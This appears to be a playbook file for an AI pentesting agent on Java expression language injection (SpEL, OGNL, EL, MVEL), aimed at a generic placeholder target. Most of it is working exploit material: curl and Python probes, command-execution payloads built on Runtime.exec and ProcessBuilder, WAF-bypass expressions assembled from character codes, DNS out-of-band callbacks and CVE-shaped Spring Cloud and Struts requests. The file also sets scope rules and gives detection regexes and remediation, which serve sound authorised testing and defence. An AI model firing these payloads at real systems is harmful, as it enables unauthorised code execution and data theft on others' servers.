---
name: expression-language-injection
category: vulnerabilities
aliases: ["el_injection", "spel", "ognl", "expression_language"]
description: "Expression language injection: find where SpEL, OGNL, EL or MVEL evaluates attacker input in a Java parameter, error path or rule editor, prove evaluation with an arithmetic control, fingerprint the parser and context from errors, then escalate to bean access, file read or command execution only as far as the context allows."
depends_on: [ssti]
---

# Expression Language Injection

Expression languages evaluate strings as code inside a larger application. SpEL,
OGNL, EL, MVEL and template engines are built to call methods and read
properties, which makes them a path to application internals and often to code
execution. The bug is an expression built from attacker input and evaluated
without a sandbox.

The parser is the boundary. A string that parses as an expression has the
authority of the code that compiled it, and the context object decides that
authority, not the payload. The same Spring version can evaluate a request value
with `StandardEvaluationContext` or `SimpleEvaluationContext`; those are
different findings.

This file owns the expression sink: the delimited string compiled outside a
template file. The template engine, its render pipeline and its sandbox escapes
belong to `ssti`; a browser-side expression is `client-side-template-injection`;
a JNDI name is `jndi-injection`; shell proof is `command-injection`'s.

## Ownership and boundary

| Question | Owner |
| --- | --- |
| Is the user string a template compiled by a template engine? | `ssti` |
| Is the evaluation in the victim browser (Vue, Angular, client Mustache)? | `client-side-template-injection` |
| Is the parsed string a JNDI lookup name rather than an expression? | `jndi-injection` |
| Is the final impact a shell command that needs its own proof? | `command-injection` |
| Is the escalation a gadget chain through a deserialization sink? | `insecure-deserialization` |
| Did a stored rule, formula or expression fire later? | `second-order` |

The discriminator is one response: `7*7` becoming `49` in a plain HTTP body is
this class; a named engine rendering the value is `ssti`'s render path.

## When this applies

Use this file when any of these are true:

- A Spring application evaluates a `@Value`, `SpelExpressionParser`, or
  `StandardEvaluationContext` expression built from input.
- A Struts 2 application maps a parameter to an OGNL expression.
- A JSF or JSP page evaluates EL from a request parameter.
- Thymeleaf, Freemarker, Velocity, or MVEL renders user-controlled templates.
- A workflow, rule engine, formula field or feature flag evaluates an expression
  string.
- An error page shows `SpelEvaluationException`, `OgnlException`, or
  `ELException`.

## When not to use

- The target has no expression language or template evaluation.
- The input is bound as a variable, not parsed as an expression; a fixed
  template that escapes the value is not this class.
- The engine runs in a strict sandbox and the program excludes sandbox escapes.
- The program excludes exploit validation or command execution.
- The only reachable expression is a client-side JavaScript template.

## Mechanism table

| # | Mechanism | Concrete surface | What makes it injectable | First test |
| --- | --- | --- | --- | --- |
| M1 | Expression parameter | `spel=`, `expression=`, `el=`, `rule=`, `filter=` where the endpoint compiles the value | the parameter is parsed as an expression, not read as data | E2, E4 |
| M2 | Annotation or config value | `@Value("#{...}")`, a property resolved on refresh, a connector config field | the property is resolved as an expression after storage | E7 |
| M3 | Error and log path | an exception message or MDC value evaluated by an error template or logging pattern | the formatter evaluates the message, not the request handler | E2, E7 |
| M4 | Rule, formula or editor | workflow rules, calculated fields, alert conditions, segment builders | the stored string is compiled with the app context | E11 |
| M5 | Template expression | `[[...]]` preprocessing, `__${...}__`, a template with an expression placeholder | the expression is evaluated during render | E3 (hand to `ssti` for render) |
| M6 | Management surface | an admin console or actuator-style endpoint that evaluates input | the feature exists to evaluate code, which is the sink | E7 |
| M7 | Framework parameter binding | a framework resolves a request value as a language expression (OGNL in Struts, SpEL in a Spring view) | the binding layer compiles the value before the handler sees it | E8 |
| M8 | Second-order expression | a stored name, saved query, report filter or notification template evaluated later | write and evaluation are different requests | E11 |
| M9 | Sandbox with a capability | a restricted context still allows a method on an object that reaches file or process primitives | the sandbox checks names, not capabilities | E13 |
| M10 | Client-side lookalike | a browser framework interpolates the value in the page | the server never evaluates it; the curl body keeps the braces | E1, E3 |

## Language and syntax matrix

| Language | Typical syntax | Type access | Where it hides |
| --- | --- | --- | --- |
| SpEL | `${...}`, `#{...}` | `T(java.lang.Runtime)` | Spring parameters, `@Value`, cached expressions |
| OGNL | `%{...}`, `#{...}` | `@java.lang.Runtime@getRuntime()` | Struts 2 params and namespaces, Confluence-style OGNL |
| EL | `${...}`, `#{...}` | limited; method invocation depends on the version | JSP, JSF, Servlet containers |
| MVEL | `@{...}` or a bare expression | `java.lang.Runtime` | rule engines, workflow engines, older Spring stacks |
| Thymeleaf | `*{...}`, `[[...]]`, `__${...}__` | Spring beans and `T()` | Spring MVC views and attributes |
| Groovy | `${...}` in a template, or a bare script | full Groovy | template engines, script consoles, CI steps |

Telling the languages apart with one or two requests:

- `${7*7}` returns `49` in SpEL and EL; OGNL often uses `%{7*7}`.
- `T(java.lang.System)` works in SpEL; OGNL uses `@java.lang.System@`.
- Thymeleaf preprocessing uses `[[...]]` inside text and `__${...}__` in attributes.
- Freemarker uses `<#assign>` and `${...}` with a different object model.
- A bare `7*7` that evaluates suggests MVEL or a rule engine.

Send the arithmetic form first, then type access. The error text usually names
the parser, which narrows the context you test next.

## Evaluation context and sandbox model

The same parser with a different context is a different finding:

| Context | What it allows | What it blocks |
| --- | --- | --- |
| `StandardEvaluationContext` | type references, constructors, bean references, method calls | nothing by default |
| `SimpleEvaluationContext.forReadOnlyDataBinding()` | property reads on the root object, no type references | `T()`, constructors, most bean access |
| `SimpleEvaluationContext.forPropertyAccessors(...)` | the registered accessors | everything else |
| OGNL with a restricted `MemberAccess` | the allowlisted methods | the rest, version-dependent |
| EL with resolvers | the registered resolvers | undeclared identifiers |
| Thymeleaf Spring dialect | Spring beans and SpEL restrictions | depends on the configured dialect |

A sandbox that blocks `T()` may still allow bean references, and one that blocks
both may allow a method on a user-supplied object. E13 enumerates what the
context permits instead of guessing one bypass.

## Expression injection points

Four injection points, and the delivery is separate from each:

1. **Template injection.** The user string is the template, not the data. The
   render path belongs to `ssti`; this file keeps the expression inside it.
2. **Expression parameter.** A `spel=`, `expression=`, or `rule=` parameter is
   evaluated.
3. **Annotation or config injection.** A property is resolved as an expression
   at startup or on refresh.
4. **Error path.** An exception message is evaluated by a logging or error
   template.

Delivery is first-order (the request evaluates it) or second-order (a stored
value evaluates later); E11 owns the stored case.

## Target signals

- Sending `7*7` returns `49`, `7*'7'` returns `777`, or `7+7` returns `14`.
- An expression is reflected and evaluated, not escaped.
- Error text names `SpelExpressionParser`, `Ognl`, `ExpressionFactory`, or
  `MVEL`.
- The application has a rule, formula, or template editor.
- A parameter name looks like `expression`, `spel`, `el`, `template`, or
  `rule`.
- A Spring Boot error page includes a SpEL expression in a stack frame.
- A property value in a config dump contains `#{` or `${`, or a framework
  version in a header or stack names Struts 2, Spring, or Confluence.

## Setup

```bash
export TARGET='https://app.example.com'
export HOST='app.example.com'
export PARAM='expression'
export CTRL='el-ctl-7f3a'
export TOKEN='<bearer token>'
```

## Tests

Run in order. Every positive needs the literal control in the same window: it
proves the endpoint did not do the arithmetic.

### E1 - Reflection and control

```bash
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=$CTRL" \
  -o /tmp/e1.body -w 'status=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
import os
mark = os.environ['CTRL'].encode()
body = open('/tmp/e1.body', 'rb').read()
print('marker_count', body.count(mark), 'bytes', len(body))
PY
```

Zero occurrences means the value may be evaluated in a slot you cannot see;
continue to E7 and E11 before calling the parameter inert.

### E2 - Arithmetic ladder and the control

The arithmetic is the first proof. One number is a coincidence; two different
operands plus a literal control is evaluation.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
payloads = {
    'mul':    '${31337*3}',
    'mul2':   '${7*8}',
    'strmul': "${7*'7'}",
    'ctrl':   'el-ctl-7f3a',
}
want = {'mul': '94011', 'mul2': '56', 'strmul': '777'}
for name, p in payloads.items():
    url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        st, text = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, text = e.code, e.read().decode('utf-8', 'replace')
    hit = want.get(name, '') and want[name] in text
    print(f"{name:7} status={st:<4} literal={p in text} hit={bool(hit)}")
PY
```

Reading: `hit` with `literal=False` is evaluation; a literal hit is reflection.
`94011` is the strong positive because the number is unusual. If the control also
changes, the endpoint transforms input for another reason.

### E3 - Delimiter and syntax narrowing

One request per syntax family. The point is to see which delimiters the parser
accepts and which engine answers, not to get a number on every row.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
probes = ['${7*7}', '#{7*7}', '%{7*7}', '*{7*7}', '[[${7*7}]]',
          '__${7*7}__', '7*7']
for p in probes:
    url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        st, text = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, text = e.code, e.read().decode('utf-8', 'replace')
    print(f"{p:14} status={st:<4} 49={'49' in text} literal={p in text}")
PY
```

Reading: `${}` and `#{}` are SpEL and EL; `%{}` is OGNL; `*{}`, `[[...]]` and
`__${...}__` suggest a template engine; a bare `7*7` suggests MVEL or a rule
engine. A server that evaluates `[[${7*7}]]` renders a template: the delimiters
belong here, the renderer and its sandbox to `ssti`.

### E4 - Method call and property access

Arithmetic proves evaluation; a method call proves the context exposes Java
objects.

```bash
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${'a'.concat('b')}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${'abc'.toUpperCase()}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${7*7}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=7*7"; echo
```

`ab` and `ABC` are method calls; `49` with the literal control unchanged is the
pair. A method error on strings but arithmetic still working is a context
statement, not a negative.

### E5 - Type access ladder

Type references decide whether the ceiling is evaluation or execution. SpEL and
OGNL shapes differ.

```bash
# SpEL type reference and a harmless static call
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${T(java.lang.System).getProperty('os.name')}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${T(java.lang.Character).toString(65)}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${T(java.lang.Math).random()}"; echo
# OGNL equivalent
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=%{@java.lang.System@getProperty('os.name')}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=%{7*7}"; echo
```

A system property name, an `A`, and an OGNL property read are capability proof
without side effects. If `T()` throws but `.concat` works, record the restricted
context and stop claiming execution.

### E6 - Bean, environment and implicit object access

A bean reference is often enough for secrets and internal URLs, and it needs no
type access.

```bash
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${@environment.getProperty('server.port')}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${@systemProperties['user.dir']}"; echo
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${@environment.getProperty('NOT_SET')}"; echo
```

A port number or a directory path is the bean answering. On JSF and JSP the same
test is an implicit object such as `param` or `pageContext`; on OGNL it is the
`#context` or `#session` value. The blank for `NOT_SET` next to a real property
is the pair.

### E7 - Spring sinks: parameter, config refresh and management surface

Spring is the highest-yield stack for this class. Test the application parameter
first, then the config and management surfaces.

```bash
# 1. application parameter passed to an expression parser
curl -sS -G "$TARGET/api/preview" --data-urlencode "expression=\${31337*3}" \
  -o /tmp/e7a.body -w 'param=%{http_code}\n'
# 2. a stored property resolved on refresh (management endpoint, lab-shaped)
curl -sS -X POST "$TARGET/api/admin/settings" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"key":"preview.pattern","value":"${31337*3}"}' \
  -o /tmp/e7c.body -w 'set=%{http_code}\n'
curl -sS -X POST "$TARGET/api/admin/settings/refresh" -H "Authorization: Bearer $TOKEN" \
  -o /tmp/e7d.body -w 'refresh=%{http_code}\n'
grep -o '94011' /tmp/e7a.body /tmp/e7d.body
```

A `94011` in the preview body is first-order evaluation; send the same request
with a literal control. A `94011` only after the refresh is M2: the stored
property was resolved later, and the write path's validation never saw it.

The Spring Cloud Gateway and Spring Cloud Function patterns are the same shape
at a framework layer, and lab targets only unless the program allows exploit
validation of a CVE:

```bash
# lab: route definition carries the expression, refresh activates it
curl -sS -X POST 'http://127.0.0.1:8080/actuator/gateway/routes/probe' \
  -H 'Content-Type: application/json' \
  -d '{"predicates":[{"name":"Path","args":{"pattern":"/probe"}}],"filters":[{"name":"RewritePath","args":{"pattern":"/probe","replacement":"${7*7}"}}],"uri":"http://example.com"}' \
  -o /tmp/e7e.body -w 'route=%{http_code}\n'
curl -sS -X POST 'http://127.0.0.1:8080/actuator/gateway/refresh' -o /tmp/e7f.body -w 'refresh=%{http_code}\n'
# lab: a routing header reaches the expression parser
curl -sS 'http://127.0.0.1:8080/functionRouter' -H 'spring.cloud.function.routing-expression: T(java.lang.Math).random()' -o /tmp/e7g.body -w 'cff=%{http_code}\n'
```

A positive is a version fingerprint plus a vulnerable pattern, not a target
finding: reproduce it only on the in-scope asset after `program_intel` confirms
exploit validation is allowed.

### E8 - Struts 2 and OGNL

OGNL on a Struts 2 request is a parser before the action. The version decides
which payload shapes the sandbox allows.

```bash
# parameter-name OGNL (string form; the exact action name comes from traffic_search)
curl -sS -G "$TARGET/orders/list" --data-urlencode '%{(7*7)}' \
  -o /tmp/e8a.body -w 'ognl=%{http_code}\n'
curl -sS -G "$TARGET/orders/list" --data-urlencode '%{@java.lang.System@getProperty("os.name")}' \
  -o /tmp/e8b.body -w 'ognl-type=%{http_code}\n'
# Content-Type OGNL and namespace OGNL are the two classic request shapes
curl -sS -X POST "$TARGET/orders/list" \
  -H 'Content-Type: %{(#_="multipart/form-data")}' \
  --data-binary 'x=1' -o /tmp/e8c.body -w 'ctype=%{http_code}\n'
curl -sS "$TARGET/%24%7B7*7%7D/orders/list.action" \
  -o /tmp/e8d.body -w 'namespace=%{http_code}\n'
```

Do not spray CVE payloads at a live Struts app. One arithmetic OGNL probe with a
literal control shows the parser is reachable; the version from E7 or a trace
says whether a known chain applies. Read the four saved bodies with `grep -l 49`
to see which shape evaluated.

### E9 - Blind: time channel

Only after E1 through E8 show no reflection. Two observables move without any
output: time and response length.

```bash
for P in \
  '${T(java.lang.Thread).sleep(5000)}' \
  '${T(java.lang.Thread).sleep(0)}' \
  '${31337*3}' ; do
  curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=$P" -o /dev/null -w "%{time_total}s  $P\n"
done
```

Three runs per row are the minimum. One slow response is noise; a stable delta
between `sleep(5000)` and `sleep(0)`, with the arithmetic row unchanged, is a
channel. On OGNL the same idea is `%{@java.lang.Thread@sleep(5000)}`. Chain the
calibrated channel to `blind-oracle-harness`.

### E10 - Blind: out-of-band

Mint the collaborator first. A resolver call inside an expression needs no
command and works where egress is limited to DNS.

```bash
export OOB='<token>.<host_hint>'
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
oob = os.environ.get('OOB', 'token.host_hint')
probes = {
    'spel-dns': '${T(java.net.InetAddress).getByName("%s")}' % oob,
    'ognl-dns': '%{@java.net.InetAddress@getByName("%s")}' % oob,
}
for name, p in probes.items():
    url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        print(name, 'status', r.status)
    except urllib.error.HTTPError as e:
        print(name, 'status', e.code)
PY
```

Then `oob_hits` with the `token`, `after_id` and `wait_seconds` 30 to 60. Quote
`remote_addr`, user-agent and path. A DNS hit is proof of evaluation; it is not
proof of code execution.

### E11 - Second-order: stored rule, formula or report filter

The evaluation point may be a job or a preview later, so store the expression,
trigger the consumer, and read the rendered artifact.

```bash
curl -sS -X POST "$TARGET/api/rules" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"name":"probe","expression":"${31337*3}","enabled":true}' \
  -o /tmp/e11.set -w 'set=%{http_code}\n'
curl -sS -X POST "$TARGET/api/rules/preview" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" -d '{"name":"probe"}' \
  -o /tmp/e11.render -w 'preview=%{http_code}\n'
grep -o '94011' /tmp/e11.render
```

A `94011` in the preview is the evaluated rule; the stored body was accepted
earlier without evaluation. The same pattern covers saved report filters, alert
conditions and segment builders. An editor that looks inert may evaluate in the
consumer that reads it, the repeated lesson in the SSTI records.

### E12 - Capability and execution proof

Only run a command payload when the program allows exploit validation. Use a
benign command with a unique marker and read the output through the expression.

```bash
export MARK="el-$(date +%s)"
# SpEL: ProcessBuilder plus Scanner to return the output
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${new java.util.Scanner(new java.lang.ProcessBuilder('id').start().getInputStream()).next()}"; echo
# OGNL: Runtime exec, then read the stream from a second expression if needed
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=%{@java.lang.Runtime@getRuntime().exec('id')}"; echo
# marker echo, a stronger proof than a canned id string
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=\${new java.util.Scanner(new java.lang.ProcessBuilder('echo','$MARK').start().getInputStream()).next()}"; echo
```

The marker is the proof: `id` can be a sample, your own marker cannot. Record
the user from `id` and run nothing destructive. A blocked `Runtime` with
arithmetic still working is a sandbox finding; E13 is next.

### E13 - Sandbox and filter fingerprint

A restricted context or a WAF changes the payload, not the class. Walk the
members instead of re-sending the same blocked string.

```bash
# which of these is allowed tells you the context
for P in '${7*7}' "${7*'7'}" '${T(java.lang.System)}' '${@environment}'; do
  curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=$P" -o /dev/null -w '%{http_code}  %{size_download}  '"$P"'\n'
done
# WAF ladder: same expression, different encodings and generators
curl -sS -G "$TARGET/search" --data-urlencode "$PARAM=%24%7B7*7%7D"; echo
python3 - <<'PY'
import os, urllib.parse, urllib.request
word = ''.join('T(java.lang.Character).toString(%d)+' % ord(c) for c in 'Runtime')
expr = '${%s}' % word.rstrip('+')
url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': expr})
print('status', urllib.request.urlopen(url, timeout=20).status, 'expr_len', len(expr))
PY
```

The python block rebuilds `Runtime` from character codes, the same idea as
rebuilding a blocked class name from character generators in a template filter.
A 200 on the encoded form and a 403 on the plain form is a filter differential;
it does not prove the context allows the type call, and E5 answers that.

## Payload library

SpEL:

```text
${7*7}
#{7*7}
${'a'.concat('b')}
${T(java.lang.System).getProperty('os.name')}
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.lang.ProcessBuilder('id').start()}
```

OGNL:

```text
%{7*7}
#{7*7}
%{@java.lang.System@getProperty('os.name')}
%{@java.lang.Runtime@getRuntime().exec('id')}
```

EL and templates:

```text
${7*7}
#{7*7}
*{7*7}
[[${7*7}]]
```

Encoded and nested variants:

- URL-encode the delimiters: `%24%7B7*7%7D`.
- Double braces or nested expressions: `${${7*7}}`.
- Unicode escapes inside the expression; a template that includes user data.

## Deployment matrix

| Stack | Default context | Practical difference |
| --- | --- | --- |
| Spring SpEL | `StandardEvaluationContext` if misused | `T()` and constructors reachable |
| Spring `SimpleEvaluationContext` | restricted | type and bean access blocked |
| Struts 2 OGNL | sandbox depends on version | CVE-2018-11776 is a classic |
| JSF EL | `ELContext` with resolvers | method invocation depends on version |
| Thymeleaf | Spring dialect | preprocessing `[[...]]` evaluates |
| Freemarker | `?new` disabled in modern versions | older versions allow classes |
| MVEL | `MVEL.eval` | full Java access by default |
| Groovy templates | `GroovyShell` | full language access |

Check the framework version and the context type. A patched Struts or a
restricted SpEL context changes the payload, not the class.

## Decision tree

```text
parameter or field that may be evaluated
+- E2 arithmetic hit, literal control unchanged
|  +- E3 ${} or #{} -> SpEL or EL -> E4 method, E5 type, E6 bean
|  |  +- E5 T() works -> E12 capability, command only with scope
|  |  +- E5 T() blocked, E4 method works -> restricted context -> E13 members
|  |  `- E10 OOB available -> blind proof with oob_hits, then stop
|  +- E3 %{} -> OGNL -> E8 request shapes, version from E7 or trace
|  `- E3 *{} or [[ ]] or bare -> template or rule engine
|     +- template renderer -> ssti owns the render and sandbox
|     `- rule engine -> E11 stored evaluation
+- E2 hit only after a refresh or a later job
|  `- E11 second-order: name the write path and the evaluating consumer
+- E2 literal, no hit
|  +- E7 management or config surface accepts an expression -> probe there
|  `- E9 time delta stable -> blind evaluation -> E10 before a command claim
+- E2 blocked with an error or 403
|  `- E13: encoded form, character generator, allowed members
`- no output, no error, no hit
   `- record the control and the reopen condition; do not call it absent
```

## Validation

An expression finding is proved by evaluation with a control, then by a
capability. In order:

1. Evaluation pair: two operands (`${31337*3}` and `${7*8}`) return `94011` and
   `56`, and the literal control is not evaluated.
2. Parser attribution: two probes agree. `%{7*7}` plus `@class@` names OGNL;
   `${}` with `T()` names SpEL; an implicit object names EL. One `49` does not
   name the engine.
3. Context: the sandbox answer is recorded, not inferred. Say which of
   arithmetic, method, type access and bean access worked.
4. Capability: read a property or bean value the endpoint never returns, with the
   exact bytes.
5. Execution: a unique marker echoed by the shell appears in the response, and
   the process output is captured, not assumed.
6. Blind: the time delta has a control and three runs, or a collaborator hit
   exists with `remote_addr` and the request that fired it.
7. Second order: the rendered artifact shows `94011` while the control shows
   `31337*3`; capture the artifact, not only the trigger request.

Disconfirm with the false-positive table below. A blocked payload proves a
filter exists, never that the context is safe; an empty `T()` result proves the
sandbox rejected a name, not that no capability is reachable.

## False positives

| What it looks like | Why it mimics EL injection | Discriminator |
| --- | --- | --- |
| The expression is echoed | a literal `${7*7}` appears in the response | the control must show `49`, not the braces |
| The result is coincidence | app logic normalizes or computes the number | use `${31337*3}` |
| The sandbox blocks `T()` | arithmetic works but type access does not | the finding is the evaluation and the context, not RCE |
| A WAF rewrites the payload | a 403 on `${` is the defense | try the encoded form within scope; a block is not safety |
| Client-side evaluation | a browser framework interpolates the value | plain curl keeps the braces; no server change |
| The command ran on your host | a callback or marker appears without target execution | source address and process evidence must be the target |
| Another service evaluated the value | a marketing or report vendor compiles it, not the target | name the engine and the host that produced the output |
| A cached response from a prior probe | a marker appears although you never sent it | unique control, cache-busting query, second clean request |
| An error page quotes the expression | the trace shows the payload as source | an error without evaluation is a fingerprint; continue from E13 |

Two rules:

- Arithmetic working while `T()` throws is the context boundary, not a failed
  finding, and it is worth filing when the parameter is user-controlled.
- A patched version does not clear a custom expression; the CVE list bounds the
  payload family, not the sink.

## Chain to impact

| Chain | Steps | Owner or basis |
| --- | --- | --- |
| SpEL arithmetic to RCE | evaluation, then a property, then a marker command with scope | E2, E5, E12 |
| OGNL to Struts RCE | a parameter or namespace reaches OGNL; the version decides the payload | E8 |
| Expression to file read | `java.nio` or a framework helper reads a config | capability first, state path bounds |
| Expression to internal bean | read a data source or token from the app context | `validating-credentials` |
| Expression to SSRF | a URL class or helper fetches an internal address | `ssrf` owns the fetch and port map |
| Sandbox escape to host | a context object reaches file or process primitives | E13, then `insecure-deserialization` |
| Stored rule to execution | a low-privilege editor writes what a job evaluates | E11, `second-order` |

Impact ladder:

1. Evaluation with a control: medium at best without a capability.
2. Property disclosure: a non-secret config value; low unless it is a key.
3. Secret or file read: keys, database credentials, a readable config; validate
   the credential before claiming access.
4. Code execution: own marker echoed by the process, `id`, hostname; minimal
   host proof, no destructive commands.
5. Sandbox escape or deserialization: a benign marker object is a critical
   primitive on its own.

The context is the finding. A production `StandardEvaluationContext` fed by a
request parameter is a critical sink even if one payload is blocked; a test-only
template engine with no user input is not.

## Evidence bar

| Grade | What you hold | What it supports | What it does not |
| --- | --- | --- | --- |
| E1 | reflected payload, literal control | a lead | no evaluation, no finding |
| E2 | arithmetic pair plus a parser fingerprint | expression evaluation, medium at best | no capability or impact |
| E3 | E2 plus property or bean disclosure with bytes | disclosure impact | no execution |
| E4 | E3 plus a unique-marker command output | code execution | sustained access claims |
| E4 blind | stable time delta with control, or a collaborator hit bound to the request | blind evaluation | impact without extraction proof |

Before filing: the evaluation pair, the capability request and the controls are
captured through the platform; the parser and version are written down; the
context type is named; the ceiling is stated. Not proof: a rendered page, a
reflected payload containing `49`, a blocked payload, a stack trace alone, a
client-side DOM change, a canned `id` sample.

## Platform execution path

1. `chain-building` with `vulnclass="expression-language-injection"` for the
   class skeleton and proof bar; `vulnclass="ssti"` for a template renderer;
   `text` when a name does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` for scope and
   exploit-validation rules; `action="detail"` when payloads are bounded.
3. `traffic_search` `host` with `contains` for expression parameters
   (`expression`, `spel`, `rule`, `preview`, `settings`) or `body_contains` for
   `#{` or `${`; `traffic_get` `id`; `traffic_blob` `hash` when truncated. Replay
   through the capture proxy so the pair is stored.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`;
   `action="register"` `max_accounts=2` when needed; `action="delete"` or
   `action="release_lease"` at the end.
5. `oob_create` with `purpose` naming the sink and a short `ttl_minutes`; use the
   `url` host inside `InetAddress`; then `oob_hits` with `token`, `after_id` and
   `wait_seconds` 30 to 60, quoting `remote_addr`, `user_agent` and path.
6. `insert_assets` a `service` for the Java service and an `endpoint` for the
   parameter or admin route, with upper-case `method` and `params`.
7. `record_fact` once per verdict: `summary` the classification, `detail` the
   parser, context, parameter and ceiling, `evidence` one line with the marker,
   `confidence` `observed` or `inferred`; keep the control in `facts[]`.
8. `report_finding` with `vulnclass="expression-language-injection"`, a title
   `name` (class plus feature plus parameter), `severity`, `summary`, `evidence`,
   `description` with the parser, context and root cause, `impact` bounded to the
   ceiling, `remediation`, `asset_ids`, `intent_id`, and `traffic_refs` roles
   `baseline` and `proof`.
9. `bind_finding_traffic` with `finding_id` and the verified refs, then
   `get_finding_traffic` and `update_finding_report` with the `evidence_version`
   read; `list_findings` for duplicates.
10. `browser_session` for an admin-only editor; `js_pipeline` when the parameter
    is only in the client bundle; `update_finding_escalation` only when a
    capability raises the ceiling.

## Safety and stop rules

- Stop at evaluation plus one capability. A command runs only when the program
  allows exploit validation and the command is benign (`id`, `echo` marker).
- Never run a destructive command, a reverse shell, or a payload that changes
  data to prove execution.
- One expression per request and one token per expression; a ladder in a loop
  trips rate limits and alerts.
- Do not spray CVE payloads. Fingerprint the version, then test the one shape it
  supports.
- On a stored editor, capture the rendered artifact and stop; do not leave a
  payload that later fires for other users.
- If the program excludes exploit validation, record evaluation and context,
  then stop.

## Detection engineering

- A response containing `49` or `94011` for a `${...}` request.
- An error naming `SpelExpressionParser`, `Ognl`, `ExpressionFactory` or `MVEL`.
- A request with `${`, `#{`, `%{` or `*{` in a parameter or header.
- A template or rule render with a user-controlled expression body.
- A command output or marker in a response, or a type access error.

```text
request =~ /(\$\{|#\{|%\{|\*\{).*(T\(|@[a-z]+\.|getRuntime|ProcessBuilder)/
response =~ /SpelEvaluationException|OgnlException|ELException/
app.log =~ /expression .*(evaluated|compiled)/
```

A rule on `${` also fires on legitimate templating syntax in JSON bodies;
correlate with the endpoint before alerting.

## Remediation

- Never evaluate user input as an expression.
- Use `SimpleEvaluationContext` with restricted access.
- Disable `T()` and bean references.
- Treat user data as a variable, not a template.
- Sandbox the template engine; the render path is `ssti`'s remediation.
- Allowlist the expressions the app needs, and validate the compiled form, not
  the input string.
- Add `${31337*3}` and a literal control to the test suite.

```java
// Restricted context: no type references, no bean access
SimpleEvaluationContext ctx = SimpleEvaluationContext
    .forReadOnlyDataBinding().build();
```

```python
# Do not evaluate user input
template = env.from_string(FIXED_TEMPLATE)
template.render(value=user_input)
```

## Tooling and lab

Use a local Spring or Struts app: the E2 ladder is the detector, the type and
bean probes are capability tests, and E11 is the second-order sink.

## Case shapes

- **Spring.** A `spel` parameter is evaluated; `T()` reaches Runtime.
- **Struts.** An OGNL parameter executes a command.
- **Thymeleaf.** `[[...]]` evaluates user input; the render is `ssti`'s.
- **Rule engine.** A user rule is evaluated with a privileged context.
- **Error page.** A SpEL expression in an error is evaluated.

## Operator checklist

1. Send `${31337*3}` and a control; look for `94011`.
2. Try a property access.
3. Try `T()` only in a lab or with scope.
4. Record the engine and the context.
5. Stop at the evaluation.

## Variant notes

- **Sandbox.** A restricted context allows arithmetic only.
- **Encoding.** URL encoding may bypass a filter; the context still decides.
- **Template.** `[[...]]` is preprocessing; `${...}` is interpolation.
- **OGNL.** `%{}` and `@class@method`; a patched Struts blocks known payloads.

## Template-adjacent sinks

- A user string becomes the template, not the data.
- A template engine with a runtime compiler is a sink.
- A sandbox may allow property access only.
- A bean reference can reach a data source.
- A type reference can reach Runtime.

These five are `ssti`'s render path and sandbox table. Keep the expression here
and hand the engine and bypass payloads to that file.

## Version matrix

- Spring SpEL with `StandardEvaluationContext`: full access.
- Spring `SimpleEvaluationContext`: restricted.
- Struts 2 OGNL: version-dependent sandbox; Thymeleaf: `[[...]]` preprocessing.
- Freemarker: `?new` disabled in modern versions.
- MVEL: full Java access by default.

## Disclosed anchors

- CVE-2022-22965: Spring4Shell, data binding to a class loader property.
- CVE-2022-22947: Spring Cloud Gateway Actuator SpEL injection in route filters.
- CVE-2022-22963: Spring Cloud Function SpEL injection in a routing header.
- CVE-2022-26134: Confluence OGNL injection in a URI path.
- CVE-2018-11776: Struts 2 OGNL namespace injection.
- CVE-2017-5638: Struts 2 Jakarta Multipart parser OGNL RCE.
- CWE-917: Improper Neutralization of Special Elements used in an Expression
  Language.
- CWE-94: Improper Control of Generation of Code.

## Corpus basis

The corpus has no direct SpEL or OGNL record; that is a coverage fact, not a
reason to invent one. Each mechanism transfers from a record establishing the
same primitive elsewhere.

| Id | What it establishes here |
| --- | --- |
| `synack-041` | An HTTP gateway evaluated its query string as language expressions; arithmetic proved evaluation, engine errors proved interpretation, and evaluation was not RCE until a language primitive was called. Basis of E2, E3 and the execution split. |
| `synack-040` | The client bundle revealed the backend dispatch grammar, the backend evaluated the string, and a response-length delta was the oracle when output was empty. Basis of the `js_pipeline` route and the E9 blind rule. |
| `synack-024` | A blocklist matches payload strings, so alternative class members must be enumerated rather than the same string retried. Basis of the E13 ladder. |
